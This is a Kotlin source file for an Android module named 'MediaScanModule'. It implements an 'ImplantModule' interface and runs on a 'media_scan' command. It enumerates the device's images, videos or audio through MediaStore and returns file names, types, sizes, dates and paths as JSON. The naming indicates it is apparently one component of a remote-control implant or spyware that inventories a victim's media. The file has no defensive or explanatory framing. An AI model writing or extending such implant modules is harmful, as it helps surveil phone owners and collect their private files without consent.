package com.platform.agent.modules

import android.content.Context
import android.net.Uri
import android.os.Build
import android.provider.MediaStore
import org.json.JSONArray
import org.json.JSONObject

object MediaScanModule : ImplantModule {
    override val commandName = "media_scan"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val kind = params.optString("kind", "images").lowercase()
        val limit = params.optInt("limit", 50).coerceIn(1, 500)

        val collectionUri: Uri = when (kind) {
            "images" -> if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                MediaStore.Images.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
            } else {
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            }
            "video", "videos" -> if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                MediaStore.Video.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
            } else {
                MediaStore.Video.Media.EXTERNAL_CONTENT_URI
            }
            "audio" -> if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                MediaStore.Audio.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
            } else {
                MediaStore.Audio.Media.EXTERNAL_CONTENT_URI
            }
            else -> return JSONObject().put("ok", false).put("error", "invalid_media_kind").put("kind", kind)
        }

        val projection = mutableListOf(
            MediaStore.MediaColumns._ID,
            MediaStore.MediaColumns.DISPLAY_NAME,
            MediaStore.MediaColumns.MIME_TYPE,
            MediaStore.MediaColumns.SIZE,
            MediaStore.MediaColumns.DATE_ADDED
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            projection.add(MediaStore.MediaColumns.RELATIVE_PATH)
        } else {
            @Suppress("DEPRECATION")
            projection.add(MediaStore.MediaColumns.DATA)
        }

        val items = JSONArray()
        return try {
            context.contentResolver.query(
                collectionUri,
                projection.toTypedArray(),
                null,
                null,
                "${MediaStore.MediaColumns.DATE_ADDED} DESC"
            )?.use { cursor ->
                val idIdx = cursor.getColumnIndex(MediaStore.MediaColumns._ID)
                val nameIdx = cursor.getColumnIndex(MediaStore.MediaColumns.DISPLAY_NAME)
                val mimeIdx = cursor.getColumnIndex(MediaStore.MediaColumns.MIME_TYPE)
                val sizeIdx = cursor.getColumnIndex(MediaStore.MediaColumns.SIZE)
                val dateIdx = cursor.getColumnIndex(MediaStore.MediaColumns.DATE_ADDED)
                val relIdx = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    cursor.getColumnIndex(MediaStore.MediaColumns.RELATIVE_PATH)
                } else {
                    @Suppress("DEPRECATION")
                    cursor.getColumnIndex(MediaStore.MediaColumns.DATA)
                }

                var count = 0
                while (cursor.moveToNext() && count < limit) {
                    items.put(
                        JSONObject()
                            .put("id", if (idIdx >= 0) cursor.getLong(idIdx) else -1L)
                            .put("name", if (nameIdx >= 0) cursor.getString(nameIdx) ?: "" else "")
                            .put("mime_type", if (mimeIdx >= 0) cursor.getString(mimeIdx) ?: "" else "")
                            .put("size_bytes", if (sizeIdx >= 0) cursor.getLong(sizeIdx) else 0L)
                            .put("date_added", if (dateIdx >= 0) cursor.getLong(dateIdx) else 0L)
                            .put("path", if (relIdx >= 0) cursor.getString(relIdx) ?: "" else "")
                    )
                    count += 1
                }
            }
            JSONObject()
                .put("ok", true)
                .put("kind", kind)
                .put("count", items.length())
                .put("items", items)
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "media_scan_failed")
        }
    }
}
